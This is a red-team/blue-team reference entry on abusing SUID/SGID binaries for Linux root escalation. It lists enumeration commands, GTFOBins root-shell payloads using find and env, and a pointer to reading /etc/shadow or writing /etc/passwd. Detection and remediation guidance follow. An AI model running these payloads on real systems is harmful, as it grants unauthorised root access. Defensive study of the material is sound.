---
id: PE-SUID-GTFOBINS-2
title: "SUID/SGID Binary Abuse via GTFOBins"
category: privilege-escalation
attack: ["T1548.001"]
platforms: ["linux"]
tags: ["suid", "sgid", "gtfobins", "setuid", "misconfiguration"]
tools: ["find", "linpeas"]
risk: high
---
# SUID/SGID Binary Abuse via GTFOBins

> **ATT&CK:** T1548.001 · **Category:** Privilege Escalation · **Platforms:** linux · **OPSEC risk:** high

## Overview

The SUID/SGID bit makes a binary run with its owner's (often root's) privileges regardless of who launches it. A non-standard or abusable SUID-root binary - an interpreter, editor, or a tool with a built-in shell/file primitive (find, env, tar, cp, nmap's legacy interactive mode, etc.) - lets an unprivileged user execute code as root. Enumeration is via 'find' and cross-referencing each hit against GTFOBins' documented 'suid' payloads.

## Commands

```bash
# List SUID-root binaries. Diff against a clean baseline and look up each on GTFOBins for a documented 'suid' escalation.
find / -perm -4000 -type f 2>/dev/null
# List SGID binaries for group-based escalation.
find / -perm -2000 -type f 2>/dev/null
# GTFOBins payload when /usr/bin/find is SUID-root: -exec runs sh and -p prevents it dropping the elevated EUID.
find . -exec /bin/sh -p \; -quit
# GTFOBins payload when /usr/bin/env is SUID-root; -p keeps EUID 0 for an immediate root shell.
env /bin/sh -p
# Confirm the SUID bit (-rwsr-xr-x) on a candidate; SUID binaries with file read/write primitives (dd, tar, tee) can instead read /etc/shadow or write /etc/passwd without a direct shell.
getcap -r / 2>/dev/null; ls -la <SUID_BINARY>
```

## Detection & OPSEC

A new or non-baseline SUID-root binary is a durable on-disk IOC caught by file-integrity monitoring (AIDE, Tripwire) and periodic 'find / -perm -4000' sweeps; package verification (dpkg -V, rpm -Va) flags binaries whose permissions drifted from the vendor baseline. Execution of an abusable SUID binary that immediately spawns a '-p' (privilege-preserving) shell is visible to auditd execve logging and EDR via the euid=0 shell with low-priv parentage. Medium noise; the persistent SUID file is the main signal.

## Remediation

Minimise SUID/SGID: remove the bit from binaries that don't need it (chmod u-s), mount user/removable filesystems nosuid, and maintain an allowlisted SUID baseline enforced by FIM with alerts on new entries. Prefer Linux capabilities over blanket SUID where elevation is genuinely required, and keep the few legitimate SUID binaries patched. Run regular SUID sweeps and compare against GTFOBins to catch abusable binaries introduced by packages or admins.

## References

- https://attack.mitre.org/techniques/T1548/001/
- https://gtfobins.github.io/
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html

